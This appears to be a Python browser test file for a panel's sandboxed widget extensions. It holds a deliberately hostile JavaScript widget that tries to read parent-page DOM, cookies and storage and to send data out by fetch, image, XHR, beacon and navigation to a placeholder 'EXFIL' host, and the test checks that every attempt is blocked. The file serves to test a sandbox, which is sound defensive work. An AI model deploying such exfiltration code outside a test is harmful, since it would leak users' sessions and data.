"""Browser tests for stage 6 (playbook `panel` blocks and sandboxed extensions): Playwright and axe-core, test tooling only
(see test_e2e.py for where they are found). Every shipped block is drawn in light and dark, on a phone and a desktop."""
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from panel_env import HOSTILE, PanelEnv  # noqa: E402
from test_e2e import find_tools  # noqa: E402
from test_health_support import add_session  # noqa: E402
from test_lifecycle import free_port  # noqa: E402
from widgets_support import IDS, PLAYBOOKS, seed, write  # noqa: E402

from aipb import events  # noqa: E402
from aipb.layout import Layout  # noqa: E402

HERE = os.path.dirname(os.path.abspath(__file__))

# A hostile widget: it tries every way out it can think of and writes down what happened.
EXTENSION = r'''
var out = [], root = document.getElementById("root");
function say(k, v) { out.push(k + "=" + v); root.textContent = out.join(" ; "); }
function tryIt(k, fn) { try { var r = fn(); say(k, r === undefined || r === null || r === "" ? "nothing" : "REACHED"); } catch (e) { say(k, "blocked"); } }
tryIt("parentdom", function () { return window.parent.document.body; });
tryIt("topdom", function () { return window.top.document.title; });
tryIt("cookie", function () { return document.cookie; });
tryIt("storage", function () { return window.localStorage.length + 1; });
say("origin", String(window.origin));
fetch("EXFIL/exfil-fetch").then(function () { say("fetch", "REACHED"); }, function () { say("fetch", "blocked"); });
fetch("PANEL/api/overview", { credentials: "include" }).then(function () { say("api", "REACHED"); }, function () { say("api", "blocked"); });
var img = new Image(); img.onload = function () { say("img", "REACHED"); }; img.onerror = function () { say("img", "blocked"); }; img.src = "EXFIL/exfil-img";
try { var x = new XMLHttpRequest(); x.open("GET", "EXFIL/exfil-xhr", false); x.send(); say("xhr", "REACHED"); } catch (e) { say("xhr", "blocked"); }
try { navigator.sendBeacon("EXFIL/exfil-beacon", "d"); } catch (e) {}
aipb.onData(function (d) { say("data", Object.keys(d).join(",")); say("rows", d.targets.length > 0 ? "yes" : "no"); });
aipb.request("config").then(function () { say("undeclared", "REACHED"); }, function () { say("undeclared", "blocked"); });
setTimeout(function () { try { location.href = "EXFIL/exfil-navigate"; } catch (e) {} }, 1500);
'''


class WidgetBrowserTests(unittest.TestCase):
    def test_playbook_pages_widgets_and_extensions(self):
        node, pw, axe = find_tools()
        if not (node and pw and axe):
            self.skipTest(f"browser tools not found (node={node}, playwright dir={pw}, axe-core={axe}); set NODE, PW_DIR, AXE_JS")
        env = PanelEnv(data=True)
        port = free_port()
        shots = os.environ.get("PANEL_SHOTS") or tempfile.mkdtemp(prefix="panel-shots-")
        try:
            s = env.s
            s.aipb("install", os.path.join(PLAYBOOKS, "uptime"), "--answers",
                   s.answers(TARGETS=env.http.url + "/ok", AI_DIAGNOSIS="off", CHANNELS="telegram", HISTORY="summary"))
            for pid in IDS:
                if pid == "uptime":                       # really installed: only add its data
                    tmp = tempfile.mkdtemp()
                    src = seed(tmp, pid)
                    pdir = os.path.join(s.root, "playbooks", pid)
                    for name in ("state.json", "summary.json", "incidents.json"):
                        shutil.copy(os.path.join(src, name), pdir)
                    shutil.copytree(os.path.join(src, "data"), os.path.join(pdir, "data"), dirs_exist_ok=True)
                    shutil.rmtree(tmp)
                else:
                    seed(s.root, pid)
            saved = dict(os.environ)
            os.environ.update(s.env)
            L = Layout(s.root)
            for pid in IDS:
                events.record("notification", pid, L, channel="telegram", result="ok", severity="warning", title=f"{pid}: " + HOSTILE[0])
            from aipb import timeline
            timeline.add("walked the dog " + HOSTILE[1])
            os.environ.clear()
            os.environ.update(saved)
            # one unknown widget type, as an older panel would meet a newer block
            path = os.path.join(s.root, "playbooks", "reminders", "code", "playbook.json")
            m = json.load(open(path, encoding="utf-8"))
            m["panel"]["widgets"].insert(1, {"type": "hologram", "title": "From the future"})
            write(path, m)
            ext = os.path.join(s.root, "panel-ext", "my-view")
            write(os.path.join(ext, "extension.json"), {"version": 1, "playbook": "uptime", "title": "My targets",
                  "sources": {"targets": {"state": "state.json", "path": "$.targets[*]"}}})
            write(os.path.join(ext, "widget.js"), EXTENSION.replace("EXFIL", env.http.url).replace("PANEL", f"http://127.0.0.1:{port}"))
            s.aipb("panel", "install", "--port", str(port))
            db = os.path.join(s.root, "panel-data", "panel.sqlite")
            for _ in range(50):
                if os.path.exists(db):
                    break
                time.sleep(0.1)
            time.sleep(1.0)
            cookie = add_session(db)
            before = len(env.http.requests)
            run_env = {**os.environ, "PANEL_URL": f"http://127.0.0.1:{port}", "COOKIE": cookie, "PW_DIR": pw, "AXE_JS": axe,
                       "SHOTS": shots, "IDS": ",".join(IDS), "PATH": os.path.dirname(node) + os.pathsep + os.environ.get("PATH", "")}
            out = subprocess.run([node, os.path.join(HERE, "e2e_widgets.mjs")], env=run_env, capture_output=True, text=True, timeout=900)
            self.assertEqual(out.returncode, 0, out.stderr[-3000:])
            res = json.loads(out.stdout.strip().splitlines()[-1])
            print("\nwidget browser notes:", *res["notes"], sep="\n  ")
            print("screenshots:", shots)
            self.assertEqual(res["fails"], [], "\n".join(res["fails"]))
            leaked = [str(r) for r in env.http.requests[before:] if "exfil" in str(r)]
            self.assertEqual(leaked, [], "the sandboxed widget reached the network")
        finally:
            env.close()


if __name__ == "__main__":
    unittest.main()
